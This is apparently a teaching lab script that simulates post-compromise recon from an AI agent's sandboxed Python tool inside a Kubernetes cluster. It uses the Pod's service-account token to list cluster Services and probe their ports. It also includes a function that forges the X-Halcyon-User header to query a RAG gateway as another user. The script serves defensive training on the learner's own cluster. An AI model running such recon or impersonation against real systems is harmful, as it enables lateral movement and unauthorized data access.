"""Lab 60: cluster recon a compromised shell tool can do from inside the sandbox Pod.

Run it the way the agent's run_python tool would, from inside the cluster. It never prints the service-account
token; it only uses it. Everything it reaches is the learner's own cluster. The point is to see which lateral
paths earlier labs already closed (Ollama by Lab 9, Milvus by Lab 48) and which are still open (step-ca, the
gateway with a forged user, the Lab 40 DNS zone), so Lab 61 and Lab 69 know what to shut.
"""
import json
import socket
import ssl
import urllib.request

SA = "/var/run/secrets/kubernetes.io/serviceaccount"  # the Pod's projected token lives here
API = "https://kubernetes.default.svc"                # the cluster's API server, reachable from any Pod


def token() -> str:
    with open(f"{SA}/token", encoding="utf-8") as f:
        return f.read().strip()  # used below, never printed


def api_get(path: str) -> dict:
    ctx = ssl.create_default_context(cafile=f"{SA}/ca.crt")
    req = urllib.request.Request(f"{API}{path}", headers={"Authorization": f"Bearer {token()}"})
    with urllib.request.urlopen(req, context=ctx, timeout=5) as resp:
        return json.load(resp)


def list_services() -> list[tuple[str, str, int]]:
    """Every Service in the cluster the `view` role can see (Lab 52 gave the shell SA that role)."""
    found = []
    for item in api_get("/api/v1/services")["items"]:
        meta, spec = item["metadata"], item.get("spec", {})
        for port in spec.get("ports", []):
            found.append((f"{meta['name']}.{meta['namespace']}.svc.cluster.local", meta["namespace"], port["port"]))
    return found


def reachable(host: str, port: int) -> bool:
    s = socket.socket()
    s.settimeout(1.5)
    try:
        s.connect((host, port))
        return True
    except OSError:
        return False
    finally:
        s.close()


def forged_user_pull(gateway: str, user: str, question: str) -> str:
    """Reach the gateway claiming to be someone else (the X-Halcyon-User header is still unchecked, Lab 28)."""
    data = json.dumps({"question": question}).encode("utf-8")
    req = urllib.request.Request(f"{gateway}/v1/rag/ask", data=data,
                                 headers={"Content-Type": "application/json", "X-Halcyon-User": user})
    with urllib.request.urlopen(req, timeout=120) as resp:
        return json.load(resp).get("answer", "")


if __name__ == "__main__":
    services = list_services()
    print(f"discovered {len(services)} service ports via the API (view role)")
    for host, ns, port in services:
        print(f"  {'OPEN ' if reachable(host, port) else 'blocked'} {host}:{port}")
